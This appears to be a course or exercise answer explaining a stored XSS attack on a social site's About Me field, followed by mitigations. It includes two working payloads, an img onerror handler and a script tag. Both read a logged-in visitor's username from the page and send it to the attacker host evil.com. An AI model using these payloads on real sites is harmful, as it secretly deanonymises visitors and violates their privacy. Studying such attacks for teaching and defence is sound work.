# Question A: Privacy Violation — Discovering Profile Visitors via Stored XSS

## Attack Vector: Stored Cross-Site Scripting (XSS)

### Premise

Eve has the ability to embed arbitrary HTML content in the *About Me* section of her profile on `friendly.com`. When another user (the *visitor*) navigates to Eve's profile page, this HTML content is rendered by the browser. Crucially, when a user is logged in, the website displays that user's username somewhere on the page.

This constitutes a **stored XSS vulnerability**: Eve stores malicious JavaScript on the server (in her About Me field), and every visitor who loads her profile page executes this script in their browser context.

### Attack Description

Eve inserts the following HTML/JavaScript into her About Me section:

```html
<img src="https://evil.com/collect?user=" alt=""
     onerror="this.src='https://evil.com/collect?user='+encodeURIComponent(document.querySelector('username-element-selector').textContent);">
```

Or, using a more direct approach with a `<script>` tag:

```html
<script>
  var img = new Image();
  var username = document.querySelector('username-element-selector').textContent;
  img.src = 'https://evil.com/log?user=' + encodeURIComponent(username);
</script>
```

(Here, `username-element-selector` is a CSS selector targeting the HTML element that renders the visitor's username — e.g., `#username`, `.user-display`, or similar, which Eve can discover by inspecting the page source.)

### Step-by-Step Mechanism

1. **Storage**: Eve crafts a script that extracts the logged-in user's username from the DOM of her profile page, and sends it to a server she controls (`evil.com`). She saves this script in her *About Me* field.

2. **Triggering**: When a logged-in user visits Eve's profile page, the server stores and serves the malicious HTML unmodified. The visitor's browser parses and executes the embedded `<script>` tag as part of rendering the page, running it in the same-origin context of `friendly.com`.

3. **Extraction**: The JavaScript reads the visitor's username from the DOM (e.g., by querying the element where the site displays the logged-in user's name at the corner of the page).

4. **Exfiltration**: The script sends an HTTP request (via `<img src>`, `fetch()`, or similar) to `evil.com`, carrying the extracted username as a query parameter (e.g., `https://evil.com/log?user=Alice`). The request is sent with the visitor's cookies, but since `evil.com` is a third-party domain, it cannot access `friendly.com`'s cookies (Same-Origin Policy protects against that); it only receives the username in the URL.

5. **Collection**: Eve monitors her server at `evil.com` and collects the usernames from the incoming requests. Each unique request corresponds to a unique visitor to her profile.

### Why This Works

- **Same-Origin Policy does not prevent this**: The script executes in the origin `friendly.com`, so it can freely read the DOM of `friendly.com` pages, including the username element.
- **No user interaction required beyond viewing the profile**: The script runs automatically on page load. The visitor merely needs to visit Eve's profile — no clicking or other action is needed.
- **The visitor is unaware**: The malicious content is embedded in an `<img>` tag or `<script>` tag within what appears to be normal profile content. There is no visual indication that an attack is occurring.

### Privacy Consequence

Through this stored XSS attack, Eve can reconstruct a log of all users who have viewed her profile page, along with their usernames. The website's stated property that "a user cannot know who visited his profile" is effectively subverted: while Eve does not learn *directly* that User X visited, she learns User X's username, which uniquely identifies them. Since the username is displayed when a user is logged in, the attack specifically targets logged-in users, revealing their real identities.

### Mitigations (for completeness)

- **Input sanitization / output encoding**: The server should escape or strip HTML/JavaScript from user-supplied content in the About Me field, or enforce a whitelist of allowed safe HTML tags and attributes.
- **Content Security Policy (CSP)**: A strict CSP header can prevent the execution of inline scripts and restrict where data can be sent.
- **HttpOnly cookies**: While not directly relevant here (the attack steals usernames from the DOM, not cookies), this protects session tokens from being read by the XSS script.
